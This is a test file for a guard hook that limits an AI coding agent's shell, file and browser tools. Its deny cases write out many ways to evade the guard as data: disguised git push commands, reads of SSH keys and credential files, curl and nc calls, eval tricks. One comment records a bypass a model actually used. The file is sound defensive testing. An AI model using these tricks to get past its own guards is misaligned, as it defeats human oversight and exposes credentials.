import { spawnSync } from 'node:child_process';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
// @ts-expect-error plain JS module without type declarations
import { decide, normPath } from '../hooks/lib/guard.mjs';
import { GUARD_HOOK_SCRIPT } from '../src/orchestrator.js';

const dirs: string[] = [];
afterEach(() => {
  for (const d of dirs.splice(0)) rmSync(d, { recursive: true, force: true });
});

const posix = {
  root: '/ws/worktrees/42',
  bash: true,
  branch: 'reqs/42_add-filter',
  branches: ['develop', 'qa', 'main'],
  remote: 'upstream',
  protected: ['/agent/data', '/agent/config.local.json', '/home/dev/.ssh', '/home/dev/.config/gh'],
  home: '/home/dev',
};
const win = {
  root: 'C:\\ws\\worktrees\\42',
  bash: true,
  branch: 'reqs/42_add-filter',
  branches: ['develop'],
  remote: 'upstream',
  protected: ['C:\\agent\\data', 'C:\\Users\\Dev\\.ssh', 'C:\\Users\\Dev\\AppData\\Roaming\\GitHub CLI'],
  home: 'C:\\Users\\Dev',
};

const bash = (command: string, guard = posix, platform = 'linux') => decide({ tool_name: 'Bash', tool_input: { command } }, guard, platform);
const tool = (name: string, input: Record<string, unknown>, guard = posix, platform = 'linux') => decide({ tool_name: name, tool_input: input }, guard, platform);

describe('PreToolUse guard: Bash in implement and fix', () => {
  it.each([
    'git push upstream HEAD',
    'git -c core.pager=cat push',
    'GIT_TRACE=1 git push --force',
    'env git push',
    'cd sub && git push',
    'echo ok; git push',
    'bash -c "git push upstream"',
    'python -c "import os; os.system(\'git push\')"',
    "node -e \"require('child_process').execSync('git push')\"",
    "python3 -c \"import subprocess; subprocess.run(['git', 'push'])\"",
    '/usr/bin/git push',
    'git.exe push',
    'git fetch upstream',
    'git pull',
    'git remote add x https://example.invalid/r.git',
    'git remote set-url --push upstream https://example.invalid/r.git',
    'git remote remove upstream',
    'git remote rename upstream other',
    'git config user.email x@example.invalid',
    'git config --global credential.helper store',
    'git credential fill',
    'git worktree add ../other develop',
    'git -C /agent/data status',
    'git -C .. log',
    'git --git-dir=/ws/clone/.git branch -D develop',
    'git --work-tree /tmp status',
    'git -c credential.helper=store status',
    'git -c remote.upstream.pushurl=https://x status',
    'git checkout develop',
    'git checkout upstream/develop',
    'git checkout -b other',
    'git checkout --detach',
    'git checkout -',
    'git switch develop',
    'git switch -c other',
    'git branch -D reqs/7_other',
    'git branch -m renamed',
    'git branch -f develop HEAD',
    'git update-ref refs/heads/develop HEAD',
    'git symbolic-ref HEAD refs/heads/develop',
    'gh pr create',
    'gh.exe auth token',
    'curl https://example.invalid',
    'wget https://example.invalid',
    'Invoke-WebRequest https://example.invalid',
    'iwr https://example.invalid',
    'nc example.invalid 80',
    'ssh git@example.invalid',
    'scp a b:',
    'powershell -Command Get-ChildItem',
    'pwsh -c ls',
    'cat /agent/data/state.db',
    'cat /agent/config.local.json',
    'cat ~/.ssh/id_rsa',
    'cat $HOME/.config/gh/hosts.yml',
    'cp /home/dev/.ssh/id_ed25519 .',
    // The bypass found live: the model restores its own environment and hides git behind a variable.
    'g=git; $g push https://example.com/r.git HEAD:refs/heads/x',
    'GIT_CONFIG_COUNT=0 git status',
    'export GIT_CONFIG_COUNT=0',
    'unset GIT_CONFIG_PARAMETERS',
    'GIT_CONFIG_GLOBAL=/tmp/g git log',
    'env -u GIT_CONFIG_SYSTEM make',
    'echo "[credential] helper = osxkeychain" > x && git -c include.path=x log',
    'printf credential.helper',
    'git-credential-osxkeychain get',
    'g=git; ${g} push origin',
    'x=$(echo git); $x push',
    '`echo git` push',
    'npm run push-docs $FLAGS',
    // git -c / --config-env: only display keys are allowed.
    'git -c alias.p=push p https://x HEAD',
    'git -c alias.x=!curl x',
    'git -c diff.external=/tmp/x diff',
    'git -c core.fsmonitor=/tmp/x status',
    'git -c core.pager=less log',
    'git --config-env=core.editor=EDITOR commit',
    'GIT_DIR=/x git status',
    'GIT_WORK_TREE=/x git status',
    // Network and plumbing.
    'git bundle create /tmp/all.bundle --all',
    'git http-push https://example.com/r.git main',
    'git daemon --export-all',
    'git send-email HEAD~1',
    'git request-pull HEAD~1 https://example.com/r.git',
    'git remote show upstream',
    'git remote-https upstream https://example.com/r.git',
    'git-push upstream HEAD',
    'git-upload-pack .',
    'git-receive-pack /tmp/r.git',
    // An unknown or valued global option before the subcommand must not hide it.
    'git --attr-source HEAD push origin x',
    'git --some-future-option value push origin x',
    'git -p --no-replace-objects fetch upstream',
    'git log --grep push', // a bare word naming a denied subcommand denies, wherever it is
    // Quotes and backslashes the shell splices away: each of these runs a plain `git push`.
    'git pu""sh origin x',
    'git "pu"sh origin x',
    "git p'u'sh origin x",
    'git \\push x',
    'g""it push origin x',
    '\\git push origin x',
    '"git" push origin x',
    "'g'it fetch",
    'git -c "al"ias.p=push p https://x HEAD',
    'git -c al\\ias.p=x p',
    'c""url https://example.com',
    'git "con"fig user.name x',
    "git $'push' x",
    "git $'\\x70ush' x",
    "git $'\\160ush' x",
    "g$'it' push",
    'git $"push" x',
    // Line continuation, brace expansion, expansions that split or build words, control characters.
    'git \\\npush',
    'gi\\\nt fetch',
    'git fe\\\ntch',
    'git re\\\r\nmote add x y',
    'git \\\r\n fetch',
    'git {push,}',
    'git pu{s,s}h',
    'git p{u,}sh',
    '{git,fetch}',
    'git ls-r{emote,}',
    'git fetch{,}',
    'git {a..b} x',
    'git$IFS fetch',
    'git${IFS}fetch',
    'git `echo` fetch',
    'git <(x) fetch',
    'git ${x:-fetch}',
    'git ${x:-push}',
    'echo $HOME && git status', // an expansion with the word git: denied (documented)
    'curl$IFS https://example.com',
    'git -calias.x=y x',
    'git fetch\u0000',
    // A glob in the program word, text run as code, xargs feeding git.
    '/usr/bin/g?t push',
    '/usr/bin/gi* fetch',
    '/usr/bin/c?rl x',
    '/usr/bin/cu* x',
    '[g]it fetch',
    'env /usr/bin/g?t fetch',
    'eval git fetch',
    'eval "gi""t" fetch',
    'builtin eval git fetch',
    'alias x="git fetch"; x',
    'source f',
    '. f',
    'echo fetch | xargs git',
    'echo x | xargs -n1 curl',
    'git fe?ch',
    'git [p]ush',
    // Home directory and credential locations.
    'cd ~ && cat .ssh/id_rsa',
    'cd',
    'cd "$HOME"',
    'cd ${HOME}/x',
    'cat "$HOME"/.ssh/id_rsa',
    'cat ~/.ss?/id_rsa',
    'ls $HOME/.aws',
    'cat ~/.netrc',
    'cat ${HOME}/.config/gh/hosts.yml',
  ])('denies: %s', (command) => {
    expect(bash(command)).toEqual(expect.any(String));
  });

  it.each([
    'npm test',
    'npm run build && npm test',
    'git status',
    'git diff --stat',
    'git add -A && git commit -m "Add the filter"',
    'git commit -m "Fix the handler; keep order"',
    'git log --oneline -5',
    'git checkout -- src/grid.ts',
    'git checkout HEAD -- src/grid.ts',
    'git checkout reqs/42_add-filter',
    'git restore src/grid.ts',
    'git stash && git stash pop',
    'git reset --hard HEAD~1',
    'git rebase -i HEAD~2',
    'git remote -v',
    'git branch',
    'git branch --show-current',
    'ls -la src',
    'grep -rn "fetch" src',
    'cat src/grid.ts',
    'npm run build -- --out $PWD/dist',
    'git -c core.pager=cat log',
    'git -c color.ui=never diff',
    'git -c user.name=Agent -c user.email=agent@example.com commit -m "x"',
    'npm install',
    'npx tsc --noEmit',
    'pip install -r requirements.txt',
    'cd src && ls',
    'ls ~/projects',
    'cat .npmrc',
    'git commit -m "Fix the push handler and the config loader"',
    'git commit -m "fix the push handler"',
    'git -c "core.pager=cat" log',
    'git show HEAD@{1}',
    'git stash pop stash@{0}',
    '{ npm test; }',
    'npm run build $X',
    'echo $PATH',
    'git commit -m "feat: x"',
    'git log -1 HEAD@{1}',
    'ls src/*.ts',
    'npx vitest run',
    'git add src/*.ts',
    'ls | xargs wc -l',
    './scripts/build.sh',
    "git commit -m 'Do not fetch twice'",
    'git log --grep "push button"',
  ])('allows: %s', (command) => {
    expect(bash(command)).toBeNull();
  });

  it('cannot be stalled: padded input is denied in linear time, and an overlong command unread', () => {
    // Was cubic: 2000 spaces took 1.3 s, 6000 about 36 s, past the hook timeout (allowed).
    const padded = `git${' '.repeat(6000)}push`;
    const t0 = performance.now();
    expect(bash(padded)).toMatch(/git push/);
    expect(bash(`git${' '.repeat(7000)}x`)).toBeNull();
    expect(bash(`${"'".repeat(3000)}x${' '.repeat(3000)}${"'".repeat(1000)}`)).toBeNull();
    expect(performance.now() - t0).toBeLessThan(200);
    expect(bash(`echo ${'a'.repeat(8001)}`)).toMatch(/too long to check/);
  });

  it('denies Bash outright outside the shell phases, and the never-allowed tools in every phase', () => {
    expect(bash('ls', { ...posix, bash: false })).toMatch(/not allowed in this phase/);
    for (const name of ['PowerShell', 'WebFetch', 'WebSearch']) expect(tool(name, {})).toMatch(/never allowed/);
  });

  it('works with Windows paths: both slash styles, Git Bash drives, case and .exe', () => {
    expect(bash('type C:\\agent\\data\\state.db', win, 'win32')).toMatch(/protected path/);
    expect(bash('cat /c/agent/data/state.db', win, 'win32')).toMatch(/protected path/);
    expect(bash('cat c:/AGENT/Data/state.db', win, 'win32')).toMatch(/protected path/);
    expect(bash('cat ~/.ssh/id_rsa', win, 'win32')).toMatch(/protected path|credential location/);
    expect(bash('cat "$USERPROFILE/.ssh/id_rsa"', win, 'win32')).toMatch(/credential location/);
    expect(bash('cd %USERPROFILE%', win, 'win32')).toMatch(/home directory/);
    expect(bash('cat %USERPROFILE%\\.ssh\\id_rsa', win, 'win32')).toMatch(/protected path|credential location/);
    expect(bash('"C:\\Program Files\\Git\\cmd\\git.exe" push', win, 'win32')).toMatch(/git push/);
    expect(bash('GH.EXE pr create', win, 'win32')).toMatch(/gh is not allowed/);
    expect(bash('git -C C:/ws/worktrees/42 status', win, 'win32')).toBeNull();
    expect(bash('git -C /c/ws/worktrees/7 status', win, 'win32')).toMatch(/outside the working directory/);
    expect(normPath('/c/Users/Dev/', 'win32')).toBe('c:/users/dev');
  });
});

describe('PreToolUse guard: file tools', () => {
  it('allows paths inside the root and denies everything outside it or protected', () => {
    expect(tool('Read', { file_path: '/ws/worktrees/42/src/a.ts' })).toBeNull();
    expect(tool('Edit', { file_path: 'src/a.ts' })).toBeNull();
    expect(tool('Grep', { pattern: 'x' })).toBeNull();
    expect(tool('Glob', { pattern: 'src/**/*.ts' })).toBeNull();
    expect(tool('Read', { file_path: '/ws/worktrees/7/src/a.ts' })).toMatch(/outside/);
    expect(tool('Read', { file_path: '/ws/worktrees/42/../7/a.ts' })).toMatch(/outside/);
    expect(tool('Write', { file_path: '/home/dev/.ssh/authorized_keys' })).toMatch(/outside/);
    expect(tool('Grep', { pattern: 'x', path: '/agent/data' })).toMatch(/outside/);
    expect(tool('Glob', { pattern: '/home/dev/**' })).toMatch(/outside/);
    expect(tool('Read', { file_path: 'C:\\ws\\worktrees\\42\\SRC\\a.ts' }, win, 'win32')).toBeNull();
    expect(tool('Read', { file_path: '/c/ws/worktrees/42/a.ts' }, win, 'win32')).toBeNull();
    expect(tool('Read', { file_path: 'D:\\other\\a.ts' }, win, 'win32')).toMatch(/outside/);
    // A protected path inside the root is still protected.
    expect(tool('Read', { file_path: '/ws/worktrees/42/data/x' }, { ...posix, protected: ['/ws/worktrees/42/data'] })).toMatch(/protected/);
  });

  it('lets other tools through', () => {
    expect(tool('TodoWrite', { todos: [] })).toBeNull();
  });

  it('throws on a guard configuration without a root (the entry denies)', () => {
    expect(() => decide({ tool_name: 'Bash', tool_input: { command: 'ls' } }, {}, 'linux')).toThrow(/root/);
    expect(decide(null, posix, 'linux')).toMatch(/malformed/);
  });
});

describe('PreToolUse guard: the hook entry', () => {
  const runHook = (stdin: string, env: NodeJS.ProcessEnv) =>
    spawnSync(process.execPath, [GUARD_HOOK_SCRIPT], { input: stdin, env: { PATH: process.env.PATH, ...env }, encoding: 'utf8' });

  it('exits 2 with the reason to deny, 0 to allow, and 2 on any error (fails closed)', () => {
    const root = mkdtempSync(path.join(tmpdir(), 'ta-guard-'));
    dirs.push(root);
    const env = { TICKET_AGENT_GUARD: JSON.stringify({ ...posix, root }) };
    const push = runHook(JSON.stringify({ tool_name: 'Bash', tool_input: { command: 'git push' } }), env);
    expect(push.status).toBe(2);
    expect(push.stderr).toMatch(/Denied by the ticket-agent guard: git push/);
    expect(runHook(JSON.stringify({ tool_name: 'Bash', tool_input: { command: 'git status' } }), env).status).toBe(0);
    expect(runHook(JSON.stringify({ tool_name: 'Read', tool_input: { file_path: path.join(root, 'a.ts') } }), env).status).toBe(0);
    // Fail closed: no configuration, a malformed one, malformed input.
    expect(runHook(JSON.stringify({ tool_name: 'Read', tool_input: { file_path: path.join(root, 'a.ts') } }), {}).status).toBe(2);
    expect(runHook(JSON.stringify({ tool_name: 'Read', tool_input: {} }), { TICKET_AGENT_GUARD: '{not json' }).status).toBe(2);
    expect(runHook('not json', env).status).toBe(2);
    expect(runHook('', env).status).toBe(2);
  });

  it('fails closed on a configuration that makes the rules throw', () => {
    const r = runHook(JSON.stringify({ tool_name: 'Bash', tool_input: { command: 'ls' } }), { TICKET_AGENT_GUARD: JSON.stringify({ root: '' }) });
    expect(r.status).toBe(2);
    expect(r.stderr).toMatch(/guard error, denied/);
  });
});

describe('PreToolUse guard: Chrome tools in smoke runs (M3)', () => {
  const smoke = { ...posix, bash: false, origin: 'https://localhost:3000' };
  const chrome = (name: string, input: Record<string, unknown>, guard: Record<string, unknown> = smoke) => tool(`mcp__claude-in-chrome__${name}`, input, guard as typeof posix);

  it('allows navigation on the allowed origin only (absolute, scheme-less, relative, case, history)', () => {
    for (const url of ['https://localhost:3000/orders', 'HTTPS://LOCALHOST:3000', 'localhost:3000/a', '/orders?id=1', 'back', 'forward']) {
      expect(chrome('navigate', { url })).toBeNull();
    }
    for (const url of ['https://example.com', 'example.com', 'http://localhost:3000', 'https://localhost:3001', '//example.com/x', 'javascript:alert(1)', 'data:text/html,x', 'file:///etc/passwd', '', 'https://localhost:3000@example.com']) {
      expect(chrome('navigate', { url })).toMatch(/navigate outside/);
    }
    expect(chrome('navigate', {})).toMatch(/navigate outside/);
  });

  it('always denies page scripts and uploads; lets the other browser tools through', () => {
    for (const name of ['javascript_tool', 'file_upload', 'upload_image']) expect(chrome(name, {})).toMatch(/not allowed in a smoke run/);
    for (const name of ['computer', 'read_page', 'find', 'form_input', 'tabs_create_mcp', 'get_page_text']) expect(chrome(name, {})).toBeNull();
  });

  it('checks every action of a browser_batch, prefixed or not; nested or malformed batches are denied', () => {
    expect(chrome('browser_batch', { actions: [{ name: 'computer', input: { action: 'screenshot' } }, { name: 'navigate', input: { url: '/x' } }] })).toBeNull();
    expect(chrome('browser_batch', { actions: [{ name: 'computer', input: {} }, { name: 'navigate', input: { url: 'https://example.com' } }] })).toMatch(/navigate outside/);
    expect(chrome('browser_batch', { actions: [{ name: 'mcp__claude-in-chrome__javascript_tool', input: {} }] })).toMatch(/javascript_tool/);
    expect(chrome('browser_batch', { actions: [{ name: 'browser_batch', input: { actions: [] } }] })).toMatch(/nested/);
    expect(chrome('browser_batch', { actions: [{ input: {} }] })).toMatch(/malformed/);
    expect(chrome('browser_batch', {})).toMatch(/without actions/);
  });

  it('allows only the listed browser tools: an unknown or new tool is denied (fail closed), top level and in a batch', () => {
    for (const name of ['evaluate_script', 'download_file', 'cookies_get', '']) expect(chrome(name, {})).toMatch(/not on the smoke run's allowlist/);
    expect(chrome('browser_batch', { actions: [{ name: 'evaluate_script', input: {} }] })).toMatch(/allowlist/);
  });

  it('recognizes the prefix and the tool in any casing before checking (no bypass by case)', () => {
    const upper = (name: string, input: Record<string, unknown>) => tool(`MCP__Claude-In-Chrome__${name}`, input, smoke as typeof posix);
    expect(upper('JavaScript_Tool', {})).toMatch(/not allowed in a smoke run/);
    expect(upper('Navigate', { url: 'https://example.com' })).toMatch(/navigate outside/);
    expect(chrome('browser_batch', { actions: [{ name: 'MCP__CLAUDE-IN-CHROME__Upload_Image', input: {} }] })).toMatch(/not allowed in a smoke run/);
    expect(chrome('browser_batch', { actions: [{ name: 'MCP__claude-in-chrome__NAVIGATE', input: { url: 'https://example.com' } }] })).toMatch(/navigate outside/);
  });

  it('denies every browser tool in a run without an allowed origin (every phase but smoke)', () => {
    expect(chrome('computer', { action: 'screenshot' }, posix)).toMatch(/not allowed in this phase/);
    expect(chrome('navigate', { url: 'https://localhost:3000' }, { ...posix, origin: null })).toMatch(/not allowed in this phase/);
  });

  it('through the hook entry: a cross-origin navigate exits 2, an allowed one 0', () => {
    const root = mkdtempSync(path.join(tmpdir(), 'ta-guard-'));
    dirs.push(root);
    const env = { TICKET_AGENT_GUARD: JSON.stringify({ ...smoke, root }) };
    const run = (url: string) =>
      spawnSync(process.execPath, [GUARD_HOOK_SCRIPT], {
        input: JSON.stringify({ tool_name: 'mcp__claude-in-chrome__navigate', tool_input: { url } }),
        env: { PATH: process.env.PATH, ...env },
        encoding: 'utf8',
      }).status;
    expect(run('https://example.com')).toBe(2);
    expect(run('https://localhost:3000/a')).toBe(0);
  });
});
